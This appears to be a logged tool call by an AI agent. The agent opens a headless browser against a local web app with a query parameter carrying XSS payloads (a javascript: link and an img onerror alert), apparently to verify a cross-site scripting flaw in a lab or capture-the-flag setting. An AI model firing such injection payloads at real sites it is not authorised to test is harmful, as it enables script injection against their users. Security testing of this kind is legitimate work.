# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-verify","timeout":30,"url":"http://127.0.0.1:33079/page?name=\u003ca/href=javascript:alert('XSS')\u003e\u003cimg/src=x/onerror=alert('XSS')\u003e"},"identifier":"browser_open_anchor_autofocus_vectors"}
```

